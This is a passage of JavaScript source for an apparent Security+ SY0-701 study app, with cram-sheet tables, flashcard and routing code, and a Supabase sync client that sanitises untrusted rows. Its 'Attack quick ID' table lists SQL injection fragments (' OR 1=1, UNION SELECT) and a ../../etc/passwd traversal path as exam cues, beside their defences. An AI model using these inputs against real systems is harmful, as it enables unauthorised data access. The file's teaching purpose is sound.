['Data owner','Accountable for classification and access decisions','Usually a business leader'],
['Data custodian','Operates the controls day to day','IT / DBA'],
['Data controller / processor','Decides purpose / acts on instructions','GDPR roles'],
['Data subject','Person the data is about','Has rights, e.g. erasure'],
['Right to be forgotten','Erasure of personal data on request','GDPR'],
['Legal hold','Preserve data for litigation','Overrides normal deletion'],
['Data sovereignty','Data subject to laws of where it is stored','Region choice in cloud'],
['Data states','At rest, in transit, in use','Different controls per state'],
['Due diligence / due care','Investigate / act reasonably on findings','Before and after decisions'],
['Attestation','Formal confirmation that controls are in place','Internal or external'],
['Right-to-audit clause','Customer may audit the vendor','Vendor contracts'],
]},
{id:'risk',title:'Risk & resilience',cols:['Term','Meaning','Example / formula'],tip:'Expect at least one calculation: SLE = AV x EF, ALE = SLE x ARO.',rows:[
['SLE','Single loss expectancy','Asset value x exposure factor ($200k x 25% = $50k)'],
['ALE','Annualized loss expectancy','SLE x ARO ($50k x 0.2 = $10k)'],
['ARO','Annualized rate of occurrence','Once every 5 years = 0.2'],
['Risk appetite','Amount of risk the organisation will pursue','Set by the board'],
['Risk tolerance','Acceptable deviation around the appetite','Thresholds'],
['Inherent / residual risk','Before / after controls','Residual is what remains'],
['Avoid','Stop the activity','Decommission the service'],
['Mitigate','Reduce likelihood or impact','Add MFA'],
['Transfer','Shift the financial impact','Cyber insurance'],
['Accept','Live with it, documented','Exception with an owner'],
['Risk register','List of risks, owners, ratings, status','Tracked over time'],
['RTO','Recovery time objective','Maximum downtime'],
['RPO','Recovery point objective','Maximum data loss (time since last good copy)'],
['Hot / warm / cold site','Ready now / partial / space only','Cost rises with readiness'],
['RAID 0 / 1 / 5 / 6 / 10','Stripe / mirror / parity / double parity / mirror+stripe','RAID 0 has no redundancy'],
['Full / incremental / differential','All / since last backup / since last full','Differential restore = full + last diff'],
['Snapshot','Point-in-time copy of a VM or volume','Fast rollback'],
['3-2-1 backups','3 copies, 2 media, 1 off site','Survives site loss'],
['UPS / generator','Short-term / long-term power','UPS bridges until the generator starts'],
]},
{id:'ir',title:'Incident response & forensics',cols:['Item','Meaning','Remember'],tip:'Order matters. Contain before you eradicate; volatile evidence first.',rows:[
['Preparation','Policies, tools, training before incidents','Phase 1'],
['Detection','Identify that an incident is occurring','Alerts, reports'],
['Analysis','Confirm scope and impact','Sandbox detonation is analysis'],
['Containment','Limit spread','Isolate hosts, block IPs, disable accounts'],
['Eradication','Remove the cause','Delete malware, close the vulnerability'],
['Recovery','Restore to normal operation','Rebuild from known-good images, monitor'],
['Lessons learned','Post-incident review','Improve the plan'],
['Order of volatility','Collect most volatile first','CPU/cache, RAM, swap, disk, logs, backups'],
['Chain of custody','Documented handling of evidence','Who, when, where, why'],
['Legal hold','Preserve relevant data','Suspends deletion'],
['E-discovery','Finding electronic evidence for legal cases','Litigation'],
['Root cause analysis','Find the underlying cause','Prevent recurrence'],
['Tabletop exercise','Discussion-based walkthrough','No systems touched'],
['Threat hunting','Proactive search without an alert','Hypothesis driven'],
]},
{id:'controls',title:'Control categories & types',cols:['Control','Category / type','Example'],tip:'Category = who/what implements it; type = what it does.',rows:[
['Technical','Category','Firewall, encryption, EDR'],
['Managerial','Category','Policy, risk assessment'],
['Operational','Category','Guards, awareness training, procedures'],
['Physical','Category','Fences, locks, bollards'],
['Preventive','Type','Blocks an incident (firewall rule, lock)'],
['Deterrent','Type','Discourages (warning banner, signage)'],
['Detective','Type','Identifies (IDS, camera, log review)'],
['Corrective','Type','Fixes after the fact (restore backup, patch)'],
['Compensating','Type','Alternative when the primary is not possible'],
['Directive','Type','Instructs (policy, signed AUP)'],
]},
{id:'auth',title:'Identity & access',cols:['Item','What it does','Distinguish from'],tip:'Federation crosses organisations; SSO is one login within one.',rows:[
['Kerberos','Ticket-based authentication (TGT)','Port 88; needs time sync'],
['LDAP','Directory queries','Port 389; LDAPS 636'],
['RADIUS','AAA for network access','Encrypts password only; UDP'],
['TACACS+','AAA for device administration','Encrypts entire payload; TCP 49'],
['SAML','XML assertions for web SSO/federation','Enterprise SSO'],
['OAuth 2.0','Delegated authorization','Grants access tokens, not identity'],
['OpenID Connect','Authentication on top of OAuth','Login with Google/Microsoft'],
['802.1X','Port-based network access control','Supplicant, authenticator, authentication server'],
['EAP-TLS','Certificates on both sides','Strongest common EAP type'],
['PEAP / EAP-TTLS','TLS tunnel, then password inside','Server certificate only'],
['MFA factors','Know, have, are, somewhere, do','Two of the same type is not MFA'],
['Passkeys / FIDO2','Phishing-resistant public-key login','Bound to the site origin'],
['JIT access','Temporary elevated rights','Reduces standing privilege'],
['Least privilege','Only the access needed','Not separation of duties'],
['Separation of duties','No one person completes a critical task','Fraud prevention'],
]},
{id:'wireless',title:'Wireless & network security',cols:['Item','Meaning','Remember'],tip:'WPA3 personal uses SAE; enterprise uses 802.1X.',rows:[
['WPA2-PSK','Shared passphrase, AES-CCMP','Vulnerable to offline dictionary attacks'],
['WPA3-SAE','Simultaneous Authentication of Equals','Resists offline guessing'],
['WPA2/3-Enterprise','802.1X with a RADIUS server','Per-user credentials'],
['WPS','PIN-based setup','Disable it; brute-forceable'],
['Evil twin','Rogue AP copying a real SSID','Captures credentials'],
['Deauthentication','Forces clients off the network','Enables evil twin or handshake capture'],
['Screened subnet (DMZ)','Public services isolated from internal LAN','Reachable from internet, not trusted'],
['Jump server / bastion','Single hardened admin entry point','Audited, MFA'],
['Proxy (forward / reverse)','Clients out / internet in','Reverse proxy hides servers'],
['Port security','Limit MAC addresses per switch port','Stops rogue devices'],
['DHCP snooping','Trust DHCP offers only on uplinks','Stops rogue DHCP servers'],
['Air gap','No network connection at all','Highest isolation'],
]},
{id:'physical',title:'Physical security & deception',cols:['Item','What it is','Exam cue'],tip:'Objective 1.2 lists these by name; expect "which control BEST..." questions.',rows:[
['Bollards','Posts that stop vehicles','Protect entrances, generators, storefronts'],
['Access control vestibule','Two interlocking doors (mantrap)','Stops tailgating; one person at a time'],
['Fencing','Perimeter barrier','Deters and delays'],
['Lighting','Illuminates the perimeter','Deterrent; helps cameras'],
['Video surveillance (CCTV)','Cameras with recording','Detective; review after events'],
['Security guard','Person who can make judgement calls','Most flexible physical control'],
['Access badge','Card or token for doors','Logs who entered and when'],
['Infrared sensor','Detects body heat / movement','Motion detection in rooms'],
['Pressure sensor','Detects weight on floors or mats','Someone is standing there'],
['Microwave sensor','Detects movement with radio waves','Larger areas, through some materials'],
['Ultrasonic sensor','Detects movement with sound waves','Room occupancy'],
['Honeypot','Decoy system that attracts attackers','Learn attacker techniques'],
['Honeynet','Network of honeypots','Larger deception environment'],
['Honeyfile','Decoy file (e.g. passwords.txt)','Alert when opened'],
['Honeytoken','Fake credential or record','Alert when used anywhere'],
]},
{id:'data',title:'Data types & classification',cols:['Term','Meaning','Remember'],tip:'Objective 3.3: know both the data types and the classification labels.',rows:[
['Regulated data','Governed by law or regulation','PII, PHI, card data'],
['Trade secret','Confidential business know-how','Recipe, source code, process'],
['Intellectual property','Legally protected creations','Patents, copyright, trademarks'],
['Legal information','Court records, contracts','Often under legal hold'],
['Financial information','Accounts, payroll, transactions','SOX and PCI DSS relevance'],
['Human-readable / non-human-readable','People can read it / needs a machine (barcode, binary)','Affects DLP and labelling'],
['Public','No impact if disclosed','Marketing material'],
['Private','Personal or internal to a person','Employee records'],
['Sensitive','Damage if disclosed','Intellectual property, PII'],
['Confidential','Very sensitive; need-to-know','Contracts, source code'],
['Restricted','Highest commercial level; named people only','Trade secrets'],
['Critical','Must always be available','Systems the business cannot run without'],
['Geolocation / geographic restrictions','Limit access or storage by location','Data sovereignty'],
['Obfuscation methods','Masking, tokenization, steganography','Hide meaning, keep usefulness'],
['Permission restrictions','ACLs and least privilege on data','Who can read or change it'],
]},
{id:'arch',title:'Architecture & infrastructure',cols:['Concept','Meaning','Exam angle'],tip:'Objectives 3.1-3.2: match the model to the requirement, and know how devices fail and connect.',rows:[
['Fail-open','Device passes traffic when it fails','Availability over security'],
['Fail-closed','Device blocks traffic when it fails','Security over availability'],
['Active vs passive device','Can block vs only observes','IPS active; IDS passive'],
['Inline vs tap/monitor','In the traffic path vs a copy of traffic','Inline can block; SPAN/tap cannot'],
['Layer 4 firewall','Filters by IP, port, protocol','Stateful packet filtering'],
['Layer 7 firewall / NGFW','Understands applications and users','App-aware rules'],
['UTM','All-in-one appliance (firewall, IPS, AV, filtering)','Small offices; single point of failure'],
['WAF','Protects web apps (SQLi, XSS)','In front of web servers'],
['Load balancer','Spreads traffic across servers','Availability and scaling'],
['Proxy (forward/reverse)','Users out / clients in','Filtering vs hiding servers'],
['Jump server','Single hardened admin entry point','Privileged access path'],
['SD-WAN','Centrally managed WAN over many links','Branch connectivity'],
['SASE','Cloud-delivered networking + security','Remote users, SaaS'],
['IaC','Infrastructure defined in version-controlled code','Repeatable, no drift'],
['Serverless','Provider runs the servers; you run functions','Customer secures code and data'],
['Microservices','App split into small services with APIs','API gateway, more attack surface'],
['Containers vs VMs','Share host kernel vs own OS on a hypervisor','VMs give stronger isolation'],
['VM escape','Guest breaks out to the hypervisor','Patch hypervisors, isolate tenants'],
['ICS / SCADA','Industrial control systems','Hard to patch; segment them'],
['RTOS / embedded','Real-time / single-purpose systems','Limited patching and resources'],
['IoT','Connected devices','Default passwords, weak updates'],
['Centralized vs decentralized','One point of control vs distributed','Central = single point of failure'],
['Architecture considerations','Availability, resilience, cost, responsiveness, scalability, ease of deployment and recovery, patch availability, power, compute','Pick the one the scenario stresses'],
]},
{id:'resilience',title:'Resilience & recovery testing',cols:['Item','Meaning','Remember'],tip:'Objective 3.4: high availability, site types, testing and backups.',rows:[
['Load balancing vs clustering','Spread load vs nodes acting as one with failover','Both raise availability'],
['Platform diversity','Different OSes / vendors','One flaw does not hit everything'],
['Multi-cloud','More than one cloud provider','Avoids single-provider outage'],
['COOP','Continuity of operations plan','Keep essential functions running'],
['Capacity planning','People, technology, infrastructure','Enough resources for growth or crisis'],
['Tabletop exercise','Discussion only','Cheapest test'],
['Simulation','Practice a realistic scenario','More realistic than tabletop'],
['Parallel processing test','Run DR systems alongside production','No impact to production'],
['Failover test','Actually switch to the backup','Most realistic, most risk'],
['Replication','Continuous copy to another system','Low RPO'],
['Journaling','Log of changes for replay after a crash','Database integrity'],
['Backup frequency','How often you back up','Sets the achievable RPO'],
['Backup encryption','Protect backup data','Backups are a breach target'],
['Generator','Long-term power','Takes time to start'],
['UPS','Short-term battery power','Bridges until the generator starts'],
]},
{id:'vuln',title:'Vulnerability management',cols:['Item','Meaning','Remember'],tip:'Objective 4.3: identify, analyse, respond, validate, report.',rows:[
['Vulnerability scan','Automated check for known flaws','Credentialed = deeper, fewer false positives'],
['Static analysis (SAST)','Review code without running it','Finds flaws early'],
['Dynamic analysis (DAST)','Test the running application','Fuzzing is a dynamic technique'],
['Package monitoring','Track third-party libraries for flaws','Supply chain / dependencies'],
['Threat feeds','OSINT, proprietary, ISAC, dark web','ISAC = industry sharing group'],
['Bug bounty','Paying outside researchers to report flaws','Responsible disclosure'],
['False positive','Alert on something that is fine','Wastes time'],
['False negative','Missed a real problem','The dangerous one'],
['CVE / CVSS','Identifier / severity score 0-10','Prioritise with context, not CVSS alone'],
['Exposure factor','% of asset value lost in an event','Used in SLE'],
['Environmental variables','Context of your environment','Internet-facing, compensating controls'],
['Exception / exemption','Documented decision not to fix (yet)','Needs an owner and review date'],
['Validation','Rescan, audit, verify','Confirm the fix worked'],
]},
{id:'pentest',title:'Assessments & penetration testing',cols:['Term','Meaning','Remember'],tip:'Objective 5.5. Older names in brackets.',rows:[
['Known environment','Testers get full information','(white box)'],
['Partially known environment','Some information given','(gray box)'],
['Unknown environment','No information given','(black box)'],
['Passive reconnaissance','No direct contact with the target','OSINT, public records'],
['Active reconnaissance','Touches the target','Port scans, banner grabbing'],
['Offensive / defensive / integrated','Red / blue / combined (purple) teams','Integrated = shared learning'],
['Physical penetration test','Test doors, badges, guards','Tailgating attempts'],
['Rules of engagement','Scope, timing, contacts, limits','Signed before testing'],
['Attestation','Formal confirmation controls are in place','Often third party'],
['Internal audit','Organisation checks itself','Reports to an audit committee'],
['External audit','Independent party','Regulators, customers'],
['Self-assessment','Team rates its own controls','Least independent'],
]},
{id:'iam2',title:'Access control, passwords & PAM',cols:['Item','Meaning','Remember'],tip:'Objective 4.6. Know each access control model by its tell-tale wording.',rows:[
['MAC','Labels and clearances set centrally','Users cannot change permissions'],
['DAC','Owner decides access','File owner shares with colleagues'],
['RBAC','Access by job role','Add someone to the Finance role'],
['Rule-based','Access by system rules','Firewall rules, time-of-day rules'],
['ABAC','Access by many attributes','Department + location + device'],
['Time-of-day restriction','Login only in set hours','Blocks after-hours misuse'],
['Identity proofing','Verify who someone is before giving an account','Onboarding'],
['Provisioning / deprovisioning','Create / remove accounts and rights','Offboarding failures are common findings'],
['Password length vs complexity','Length adds the most strength','Modern guidance favours length'],
['Password reuse / age / expiration','History, minimum age, maximum age','Minimum age stops instant cycling'],
['Password manager','Stores unique strong passwords','Reduces reuse'],
['Hard token vs soft token','Physical device vs app','Both "something you have"'],
['Password vaulting','PAM stores and rotates admin passwords','Check-out / check-in'],
['Ephemeral credentials','Short-lived credentials','Expire automatically'],
['Interoperability','Systems that work with the same IdP','Federation, standards like SAML'],
]},
{id:'malware2',title:'Malware, indicators & specialist attacks',cols:['Item','Key tell','Defence / note'],tip:'Objective 2.4. The stem usually describes the behaviour, not the name.',rows:[
['Virus','Needs a user or host file to spread','Antivirus, user training'],
['Worm','Spreads by itself over the network','Patch, segment'],
['Trojan','Looks legitimate, hides malicious function','Only install trusted software'],
['Keylogger','Records keystrokes','EDR, MFA limits the damage'],
['Spyware','Monitors activity and sends it out','Anti-malware'],
['Bloatware','Unwanted pre-installed software','Remove it; reduces attack surface'],
['Ransomware','Encrypts data, demands payment','Offline/immutable backups'],
['Downgrade attack','Forces weaker protocol or cipher','Disable old versions'],
['Collision / birthday attack','Two inputs give the same hash','Use SHA-256 or stronger'],
['Jailbreaking / rooting','Removing phone OS restrictions','MDM blocks rooted devices'],
['Side loading','Installing apps outside the app store','MDM app allow-lists'],
['Memory injection','Malicious code placed in another process','EDR'],
['Account lockout','Many failed logins','Brute force or spraying'],
['Concurrent session usage','Same account active in two places','Possible stolen credentials'],
['Blocked content','Security tools block a download or site','Something tried something'],
['Resource consumption / inaccessibility','Unusual CPU, disk, or lost access','Malware, DoS, ransomware'],
['Out-of-cycle / missing logs','Logs at odd times or gaps','Log tampering'],
['Published / documented','Breach details already public','Indicator from outside'],
]},
{id:'ops',title:'Security operations & automation',cols:['Item','What it does','Remember'],tip:'Objectives 4.1, 4.4, 4.5 and 4.7.',rows:[
['Secure baseline','Establish, deploy, maintain approved config','Measure systems against it'],
['Site survey / heat map','Map Wi-Fi coverage and interference','Placing access points'],
['BYOD / COPE / CYOD','Employee-owned / company-owned personal use / choose from a list','Deployment models'],
['Secure cookies','Cookie flags such as Secure and HttpOnly','Protect session tokens'],
['Code signing','Signs software to prove origin and integrity','Trust updates'],
['Sandboxing','Run untrusted code in isolation','Analyse malware safely'],
['Group Policy','Central Windows configuration','Enforce settings at scale'],
['SELinux','Mandatory access control for Linux','Confines processes'],
['Web filter','Blocks sites by URL, category, reputation','Agent-based or proxy'],
['DNS filtering','Blocks known bad domains at resolution','Stops C2 lookups'],
['NetFlow','Records who talked to whom, how much','Metadata, not content'],
['SNMP traps','Device pushes an alert','SNMPv3 for security'],
['Agent vs agentless','Software on the host vs remote checks','Agents see more'],
['Alert tuning','Adjust rules to cut false positives','Prevent alert fatigue'],
['Automation use cases','Provisioning, guard rails, security groups, tickets, escalation, enable/disable services, CI testing, APIs','Speed and consistency'],
['Automation risks','Complexity, cost, single point of failure, technical debt, supportability','Why automation is not free'],
]},
{id:'riskgov',title:'Risk management & governance detail',cols:['Term','Meaning','Remember'],tip:'Objectives 5.1-5.4. Wording-level details that decide close questions.',rows:[
['Expansionary appetite','Accepts more risk for growth','Start-ups'],
['Conservative appetite','Accepts little risk','Banks, healthcare'],
['Neutral appetite','Balanced','Middle ground'],
['Risk threshold','Level that triggers action','Above it, escalate'],
['KRI','Key risk indicator','Metric that warns risk is rising'],
['Risk owner','Person accountable for a risk','Named in the register'],
['Ad hoc / recurring / one-time / continuous','Risk assessment frequency types','Continuous = ongoing monitoring'],
['Exemption vs exception','Excused from a rule / allowed deviation','Both are forms of acceptance'],
['Compliance consequences','Fines, sanctions, reputational damage, loss of licence, contractual impacts','Why compliance matters'],
['Centralized vs decentralized governance','One body decides vs many units decide','Consistency vs flexibility'],
['Governance bodies','Boards, committees, government entities','Who sets direction'],
['Supply chain analysis','Assess suppliers of your suppliers','Hidden third-party risk'],
['Conflict of interest','Vendor selection compromised by relationships','Vendor selection'],
['Work order (WO)','Authorises specific work under an MSA','Like a SOW'],
['Acknowledgement','Staff confirm they read a policy','Compliance monitoring'],
]},
{id:'attacks',title:'Attack quick ID',cols:['Attack','Key indicator','Primary defence'],tip:'Read the indicator in the stem, then match.',rows:[
['Password spraying','One password across many accounts','MFA, lockout monitoring'],
['Credential stuffing','Leaked username/password pairs reused','MFA, breached-password checks'],
['Brute force','Many passwords against one account','Lockout, MFA'],
['Pass-the-hash','Reuse of NTLM hash without the password','Credential Guard, least privilege'],
['On-path (MITM)','Certificate warnings, ARP anomalies','TLS, certificate validation'],
['Replay','Captured valid data resent','Nonces, timestamps'],
['SQL injection','\' OR 1=1, UNION SELECT','Parameterized queries'],
['XSS','Script runs in other users\' browsers','Output encoding, CSP'],
['CSRF','Hidden request using the victim\'s session','Anti-CSRF tokens, SameSite cookies'],
['SSRF','Server fetches attacker-chosen URLs','Allow-lists, block metadata endpoints'],
['Directory traversal','../../etc/passwd','Input validation, chroot'],
['Buffer overflow','Overwrites memory, code execution','Bounds checking, ASLR, DEP'],
['Race condition (TOCTOU)','Change between check and use','Atomic operations, locking'],
['Typosquatting','Look-alike domain','Register variants, user training'],
['Pharming','Correct URL, wrong site (DNS altered)','DNSSEC, secure resolvers'],
['Watering hole','Compromised site the targets visit','Patching, browser isolation'],
['Smishing / vishing','SMS / voice phishing','Verification procedures'],
['DDoS (amplification)','Small requests, huge responses (DNS, NTP)','Rate limiting, scrubbing, CDN'],
['Rootkit','Hides processes and files from the OS','Secure boot, rebuild'],
['Logic bomb','Triggers on a condition or date','Code review, separation of duties'],
['Fileless malware','Runs in memory via PowerShell/WMI','EDR, application control'],
]},
];
// Flatten for search and flashcards.
function refCards(){const out=[];REF_SECTIONS.forEach(s=>s.rows.forEach(r=>out.push({sec:s.id,secTitle:s.title,cols:s.cols,row:r})));return out;}

let _refState={q:'',sec:'all',mode:'table',deck:[],i:0,flip:false,known:0};
function _refChip(k,l){
  const st=_refState;
  return `<button class="chip${st.sec===k?' selected':''}" data-sec="${esc(k)}" data-on-click="refSection(this.dataset.sec)">${esc(l)}</button>`;
}
function refSection(k){_refState.sec=k;if(_refState.mode==='cards')refDeal();else renderRef();}
function refToggleMode(){_refState.mode=_refState.mode==='cards'?'table':'cards';if(_refState.mode==='cards')refDeal();else renderRef();}
function _refCardsHtml(){
  const st=_refState,c=st.deck[st.i];
  if(!c)return `<div class="panel">Deck finished: ${st.known} of ${st.deck.length} marked as known. <button class="btn-primary" data-on-click="refDeal()">Shuffle again</button></div>`;
  const back=c.cols.slice(1).map((h,j)=>c.row[j+1]?`<div><span>${esc(h)}</span>${esc(c.row[j+1])}</div>`:'').join('');
  return `<div class="ref-card${st.flip?' flipped':''}" data-on-click="refFlip()" role="button" tabindex="0" aria-label="Flashcard, press to reveal" data-on-keydown="refFlipKey(event)">
      <div class="ref-card-k">${esc(c.secTitle)} · ${st.i+1} / ${st.deck.length}</div>
      <div class="ref-card-front">${esc(c.row[0])}</div>
      ${st.flip?`<div class="ref-card-back">${back}</div>`:'<div class="ref-card-hint">Tap to reveal</div>'}
    </div>
    <div class="ref-card-nav">
      <button class="btn-secondary" data-on-click="refStep(-1)">Back</button>
      <button class="btn-secondary" data-on-click="refStep(1,false)">Still learning</button>
      <button class="btn-primary" data-on-click="refStep(1,true)">Got it</button>
    </div>
    <div class="cloud-note" style="text-align:center">${st.known} marked as known this round</div>`;
}
function _refTablesHtml(){
  const st=_refState,q=st.q.trim().toLowerCase();
  let shown=0;
  const html=REF_SECTIONS.filter(s=>st.sec==='all'||s.id===st.sec).map(s=>{
    const rows=s.rows.filter(r=>!q||(s.title+' '+r.join(' ')).toLowerCase().includes(q));
    if(!rows.length)return '';
    shown+=rows.length;
    return `<section class="panel ref-sec" id="ref-${s.id}"><h3>${esc(s.title)} <span class="ref-n">${rows.length}</span></h3>${s.tip?`<p class="ref-tip">${esc(s.tip)}</p>`:''}
      <div class="ref-table" role="table">
        <div class="ref-row ref-head" role="row">${s.cols.map(c=>`<div role="columnheader">${esc(c)}</div>`).join('')}</div>
        ${rows.map(r=>`<div class="ref-row" role="row">${r.map((v,j)=>`<div role="cell" data-h="${esc(s.cols[j])}">${esc(v)}</div>`).join('')}</div>`).join('')}
      </div></section>`;
  }).join('');
  return shown?html:`<div class="panel">Nothing matches "${esc(st.q)}".</div>`;
}
function renderRef(){
  const st=_refState,root=document.getElementById('ref-root');
  if(!root)return;
  const chips=[['all','All'],...REF_SECTIONS.map(s=>[s.id,s.title])].map(([k,l])=>_refChip(k,l)).join('');
  root.innerHTML=`<div class="tab-head"><div class="tab-eyebrow">Cram sheet</div><h1 class="tab-title" tabindex="-1">Last-mile reference</h1>
    <div class="tab-sub">Ports, acronyms, crypto, PKI, frameworks, governance, risk maths, incident response and attack tells, written to SY0-701 depth. Search it, or drill it as flashcards.</div></div>
    <div class="ref-bar">
      <input class="cloud-input" id="ref-q" type="search" placeholder="Search e.g. 636, OCSP, RPO, SAML" value="${esc(st.q)}" data-on-input="refSearch(this.value)" aria-label="Search the cram sheet"${st.mode==='cards'?' disabled':''}>
      <button class="${st.mode==='cards'?'btn-primary':'btn-secondary'}" data-on-click="refToggleMode()">${st.mode==='cards'?'Show tables':'Flashcards'}</button>
    </div>
    <div class="chip-row ref-chips">${chips}</div>
    <div id="ref-body">${st.mode==='cards'?_refCardsHtml():_refTablesHtml()}</div>`;
}
let _refT=null;
function refSearch(v){
  _refState.q=v;clearTimeout(_refT);
  // Re-render only the results so the search box keeps focus and caret.
  _refT=setTimeout(()=>{const b=document.getElementById('ref-body');if(b)b.innerHTML=_refTablesHtml();},120);
}
function refDeal(){const st=_refState;st.deck=shuffle(refCards().filter(c=>st.sec==='all'||c.sec===st.sec));st.i=0;st.flip=false;st.known=0;renderRef();}
function refFlip(){_refState.flip=!_refState.flip;renderRef();}
function refStep(d,known){const st=_refState;if(d>0&&known)st.known++;st.i=Math.max(0,st.i+d);st.flip=false;renderRef();}

// ---------- ROUTER ----------
const ROUTES={'#/':'screen-dashboard','#/ref':'screen-ref','#/exam':'screen-sets','#/study':'screen-study','#/lab':'screen-lab','#/sy801':'screen-sy801','#/review':'screen-review','#/analytics':'screen-analytics','#/settings':'screen-settings'};
let _lastHash=null, _routedOnce=false;
function route(){
  let h=location.hash||'#/';
  if(!ROUTES[h])h='#/';
  const examOn=S.questions.length&&!S.endTime&&$('exam-screen').classList.contains('active');
  if(examOn){
    if(_lastHash&&h!==_lastHash)location.hash=_lastHash;
    return;
  }
  _lastHash=h;
  const map={'screen-ref':renderRef,'screen-dashboard':renderDashboard,'screen-sets':renderSets,'screen-study':renderStudy,'screen-lab':renderLab,'screen-sy801':renderSY801,'screen-review':renderReview,'screen-analytics':renderAnalytics,'screen-settings':renderSettingsPage};
  showScreen(ROUTES[h]);
  (map[ROUTES[h]]||renderDashboard)();
  if(_routedOnce){ const h1=document.querySelector('#'+ROUTES[h]+' h1'); if(h1)try{h1.focus({preventScroll:true});}catch(e){} }
  _routedOnce=true;
  document.querySelectorAll('.nav-item').forEach(b=>b.classList.toggle('active',b.dataset.route===h));
  document.querySelectorAll('.tab-item').forEach(b=>b.classList.toggle('active',b.dataset.route===h||(b.dataset.more||'').split(' ').includes(h)));
  document.querySelectorAll('.tab-item.active').forEach(b=>b.setAttribute('aria-current','page'));
  document.querySelectorAll('.tab-item:not(.active)').forEach(b=>b.removeAttribute('aria-current'));
  const nav=document.getElementById('app-nav');if(nav)nav.classList.remove('open');
}
window.addEventListener('hashchange',route);
document.querySelectorAll('.nav-item[data-route],.tab-item[data-route]').forEach(b=>b.addEventListener('click',()=>{location.hash=b.dataset.route;}));

// ---------- TAB RENDERERS ----------
function setTheme(t){
  document.documentElement.dataset.theme=t;
  try{localStorage.setItem('appTheme',t);}catch(e){}
  ['screen-settings','settings-layer'].forEach(id=>{
    const el=document.getElementById(id);
    if(el)el.querySelectorAll('[data-themeopt]').forEach(c=>c.classList.toggle('selected',c.dataset.themeopt===t));
  });
}
function setPref(key,val){
  PREFS[key]=Math.round(Number(val));
  if(PREFS.red>=PREFS.amber)PREFS.red=Math.max(60,PREFS.amber-300);
  savePrefs();
  refreshSettingsUI();
}
function setPrefBool(key,val){
  PREFS[key]=val==='true';
  savePrefs();
  refreshSettingsUI();
}
let _QIDX=null;
function _qIndex(){if(_QIDX)return _QIDX;const idx={};[...SEED_QUESTIONS,...PBQ_SEEDS,...SY801_MCQS,...SY801_PBQS].forEach(q=>idx[q.id]=q);return (_QIDX=idx);}
function refreshSettingsUI(){
  if($('screen-settings').classList.contains('active'))renderSettingsPage();
  if($('settings-layer').classList.contains('open'))$('settings-layer-root').innerHTML=settingsBoardMarkup('Mid-Exam','Exam is paused while Settings is open. Press Back to resume exactly where you left off.');
}
// ---------- CLOUD SYNC (optional, Supabase anon auth + RLS) ----------
const CLOUD_KEY='sy0701_cloud';
// Cloud sync talks to three SECURITY DEFINER functions over Supabase's REST API
// (see supabase/schema.sql). No client library and no Supabase Auth: a random
// sync key scopes the data, and only its sha256 is stored server-side.
const SYNC_KEY_RE=/^[A-Za-z0-9_-]{40,128}$/;
let _cloud={status:'local',message:'',syncedAt:null,busy:false};
function cloudCfg(){const c=_loadJson(CLOUD_KEY,null);return c&&c.url&&c.key&&c.syncKey?c:null;}
function saveCloudCfg(cfg){try{if(cfg)localStorage.setItem(CLOUD_KEY,JSON.stringify(cfg));else localStorage.removeItem(CLOUD_KEY);}catch(e){}}
function newSyncKey(){
  const b=new Uint8Array(32);crypto.getRandomValues(b);
  return 'sk_'+btoa(String.fromCharCode(...b)).replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
}
function setCloudState(status,message){
  _cloud.status=status;_cloud.message=message||'';
  const label=status==='online'?'Cloud synced':status==='connecting'?'Syncing…':status==='error'?'Cloud error':status==='offline'?'Offline · local':'Local storage';
  const el=document.getElementById('nav-cloud-state');
  if(el){el.textContent=label;el.classList.toggle('online',status==='online');}
  const st=document.getElementById('cloud-state');
  if(st){
    st.textContent=status==='online'?'Connected':status==='connecting'?'Syncing':status==='error'?'Error':status==='offline'?'Offline':'Local only';
    st.className='cloud-state'+(status==='online'?' online':status==='error'?' error':'');
  }
  const msg=document.getElementById('cloud-msg');
  if(msg)msg.textContent=message||'';
}
function cloudAttemptKey(a){
  if(a.key)return a.key;
  return 'legacy-'+a.at+'-'+a.mode+'-'+(a.total||0)+'-'+(a.score||0);
}
function attemptsWithKeys(){return _loadJson(ATTEMPTS_KEY,[]).map(a=>({...a,key:cloudAttemptKey(a)}));}
function rebuildStatsFromAttempts(attempts){
  const stats={};
  attempts.slice().sort((a,b)=>a.at-b.at).forEach(a=>(a.items||[]).forEach(it=>{
    const st=stats[it.id]||(stats[it.id]={a:0,w:0,last:false});
    st.a++;if(!it.ok)st.w++;st.last=!!it.ok;st.d=it.d;st.type=it.type;
  }));
  _saveJson(STATS_KEY,stats);
}
async function cloudRpc(fn,body,cfgOverride){
  const cfg=cfgOverride||cloudCfg();
  if(!cfg)throw new Error('Cloud sync is not configured.');
  const headers={'Content-Type':'application/json',apikey:cfg.key};
  if(/^eyJ/.test(cfg.key))headers.Authorization='Bearer '+cfg.key; // legacy JWT anon key
  const ctl=typeof AbortController!=='undefined'?new AbortController():null;
  const timer=setTimeout(()=>{if(ctl)ctl.abort();},15000);
  let res;
  try{res=await fetch(cfg.url+'/rest/v1/rpc/'+fn,{method:'POST',headers,body:JSON.stringify(body),signal:ctl?ctl.signal:undefined});}
  catch(e){throw new Error(e&&e.name==='AbortError'?'Supabase did not respond within 15 seconds.':'Could not reach Supabase. Check the project URL and your connection.');}
  finally{clearTimeout(timer);}
  let data=null;try{data=await res.json();}catch(e){}
  if(!res.ok){
    const m=String((data&&(data.message||data.hint))||'');
    if(res.status===401||res.status===403)throw new Error('Supabase rejected the API key. Use the publishable (or anon) key from Project Settings → API.');
    if(res.status===404||(data&&data.code==='PGRST202'))throw new Error('Sync functions not found. Run supabase/schema.sql once in the Supabase SQL editor.');
    if(/invalid sync key/i.test(m))throw new Error('The sync key is not valid.');
    if(data&&data.code==='23514')throw new Error('Supabase rejected an attempt record as invalid.');
    throw new Error('Sync failed (HTTP '+res.status+').');
  }
  return data;
}
// Rows from the cloud are untrusted: keep only known fields with sane types and ranges.
const _ID_RE=/^[A-Za-z0-9_.-]{1,48}$/;
function _cleanItem(it){
  if(!it||typeof it!=='object'||!_ID_RE.test(String(it.id||'')))return null;
  const o={id:String(it.id),ok:it.ok===true,d:/^[1-5]\.0$/.test(it.d)?it.d:null,type:/^[a-z-]{2,24}$/.test(it.type||'')?it.type:'mcq-single'};
  if(Number.isFinite(+it.sc))o.sc=Math.max(0,Math.min(1,+it.sc));
  if(Number.isFinite(+it.sec))o.sec=Math.max(0,Math.min(36000,Math.round(+it.sec)));
  if(/^[1-5]\.[0-9]$/.test(it.obj||''))o.obj=it.obj;
  if(it.h===true)o.h=true;
  return o;
}
function _cleanRemoteRow(r){
